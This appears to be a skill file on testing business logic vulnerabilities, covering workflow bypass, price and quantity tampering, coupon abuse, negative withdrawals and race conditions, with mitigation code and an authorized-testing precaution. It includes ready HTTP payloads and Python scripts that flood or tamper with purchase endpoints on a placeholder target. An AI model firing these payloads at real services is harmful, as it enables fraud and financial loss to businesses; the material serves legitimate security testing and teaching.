---
name: business-logic-testing
description: Professional skills and methodologies for testing business logic vulnerabilities
version: 1.0.0
---

# Business Logic Vulnerability Testing

## Overview

Business logic vulnerabilities are design flaws in an application's business processing workflows that can lead to unauthorized operations, data tampering, financial loss, and more. This skill set provides methods for detecting, exploiting, and mitigating business logic vulnerabilities.

## Vulnerability Types

### 1. Workflow Bypass

**Skipping Validation Steps:**
- Directly accessing final steps
- Modifying step order
- Repeated execution of steps

### 2. Price Operations

**Negative Prices:**
- Inputting negative amounts
- Causing account balance increases

**Price Tampering:**
- Modifying frontend prices
- Modifying prices in API requests

### 3. Quantity Limit Bypass

**Negative Quantities:**
- Inputting negative numbers
- Potentially causing inventory increases

**Exceeding Limits:**
- Modifying quantity limits
- Bulk operation bypasses

### 4. Time Race Conditions

**Concurrent Requests:**
- Sending multiple requests simultaneously
- Bypassing single-request limits

### 5. State Operations

**State Rollback:**
- Changing completed orders to pending payment
- Modifying order states

## Testing Methods

### 1. Workflow Analysis

**Identifying Business Processes:**
- Registration process
- Purchase process
- Withdrawal process
- Audit process

**Testing Step Skipping:**
```
Normal flow: Step 1 → Step 2 → Step 3
Test: Directly access Step 3
Test: Step 1 → Step 3 (skip Step 2)
```

### 2. Parameter Tampering

**Modifying Critical Parameters:**
```http
POST /api/purchase
{
  "product_id": 123,
  "quantity": 1,
  "price": 100.00  # Modified to 0.01
}
```

**Negative Value Testing:**
```json
{
  "quantity": -1,
  "price": -100.00
}
```

### 3. Concurrent Testing

**Sending Requests Simultaneously:**
```python
import threading
import requests

def purchase():
    requests.post('https://target.com/api/purchase', 
                  json={'product_id': 123, 'quantity': 1})

# Send 10 requests simultaneously
for i in range(10):
    threading.Thread(target=purchase).start()
```

### 4. State Modification

**Modifying Order Status:**
```http
PATCH /api/order/123
{
  "status": "completed"  # Modified to completed
}
```

**Rolling Back State:**
```http
PATCH /api/order/123
{
  "status": "pending"  # Rolled back from completed to pending
}
```

## Exploitation Techniques

### Price Operations

**Negative Prices:**
```json
{
  "product_id": 123,
  "price": -100.00,
  "quantity": 1
}
```

**Modifying Frontend Prices:**
```javascript
// Frontend code
const price = 100.00;

// Modified to
const price = 0.01;
```

**API Price Modification:**
```http
POST /api/checkout
{
  "items": [
    {
      "product_id": 123,
      "price": 0.01,  # Original price: 100.00
      "quantity": 1
    }
  ]
}
```

### Quantity Limit Bypass

**Negative Quantities:**
```json
{
  "product_id": 123,
  "quantity": -10  # May cause inventory increase
}
```

**Exceeding Limits:**
```json
{
  "product_id": 123,
  "quantity": 999999  # Exceeds single-purchase limit
}
```

### Coupon Abuse

**Repeated Use:**
```http
POST /api/checkout
{
  "coupon": "DISCOUNT50",
  "items": [...]
}

# Reusing the same coupon
```

**Inactive Coupons:**
```http
POST /api/checkout
{
  "coupon": "EXPIRED_COUPON",  # Using an expired coupon
  "items": [...]
}
```

### Withdrawal Vulnerabilities

**Negative Withdrawals:**
```json
{
  "amount": -1000.00  # May cause account balance increase
}
```

**Exceeding Balance:**
```json
{
  "amount": 999999.00  # Exceeds account balance
}
```

### Time Race Conditions

**Concurrent Purchases:**
```python
import threading
import requests

def buy():
    requests.post('https://target.com/api/purchase',
                  json={'product_id': 123, 'quantity': 1})

# Flash sale: concurrent requests
for i in range(100):
    threading.Thread(target=buy).start()
```

## Bypass Techniques

### Frontend Validation Bypass

**Direct API Calls:**
- Bypassing frontend JavaScript validation
- Sending direct API requests

**Modifying Requests:**
- Intercepting using Burp Suite
- Modifying parameters before sending

### Status Code Analysis

**Observing Responses:**
- 200 OK - Possibly successful
- 400 Bad Request - Parameter error
- 403 Forbidden - Insufficient permissions
- 500 Internal Server Error - Server error

### Error Information Exploitation

**Gaining Information from Errors:**
```
Error: "Insufficient balance, current balance: 100.00"
→ Can obtain account balance information
```

## Tool Usage

### Burp Suite

**Using Repeater:**
1. Intercept business requests
2. Modify critical parameters
3. Observe responses

**Using Intruder:**
1. Mark parameters
2. Use payload lists
3. Perform bulk testing

### Custom Scripts

```python
import requests
import json

def test_price_manipulation():
    # Test price modification
    for price in [0.01, -100, 0, 999999]:
        data = {
            "product_id": 123,
            "price": price,
            "quantity": 1
        }
        response = requests.post('https://target.com/api/purchase',
                                json=data)
        print(f"Price {price}: {response.status_code}")

test_price_manipulation()
```

## Verification and Reporting

### Verification Steps

1. Confirm ability to bypass business logic restrictions
2. Verify execution of unauthorized operations
3. Assess impact (financial loss, data tampering, etc.)
4. Record complete Proof of Concept (PoC)

### Report Key Points

- Vulnerability location and business workflow
- Executable unauthorized operations
- Complete exploitation steps and PoC
- Remediation suggestions (server-side validation, business rule checks, etc.)

## Mitigation Measures

### Recommended Solutions

1. **Server-Side Validation**
   ```python
   def process_purchase(product_id, quantity, price):
       # Retrieve real price from database
       real_price = db.get_product_price(product_id)
       
       # Validate price
       if price != real_price:
           raise ValueError("Price mismatch")
       
       # Validate quantity
       if quantity <= 0:
           raise ValueError("Invalid quantity")
       
       # Process purchase
       process_order(product_id, quantity, real_price)
   ```

2. **State Machine Validation**
   ```python
   class OrderState:
       PENDING = "pending"
       PAID = "paid"
       SHIPPED = "shipped"
       COMPLETED = "completed"
       
       TRANSITIONS = {
           PENDING: [PAID],
           PAID: [SHIPPED],
           SHIPPED: [COMPLETED]
       }
       
       def can_transition(self, from_state, to_state):
           return to_state in self.TRANSITIONS.get(from_state, [])
   ```

3. **Concurrency Control**
   ```python
   import threading
   
   lock = threading.Lock()
   
   def process_order(order_id):
       with lock:
           # Check order status
           if order.status != OrderState.PENDING:
               return "Order already processed"
           
           # Process order
           order.process()
   ```

4. **Audit Logging**
   ```python
   def log_business_action(user_id, action, details):
       log_entry = {
           "user_id": user_id,
           "action": action,
           "details": details,
           "timestamp": datetime.now()
       }
       db.log_action(log_entry)
   ```

## Precautions

- Conduct testing only in authorized environments
- Avoid causing actual business impact
- Note differences across business processes
- Maintain data consistency during testing

```
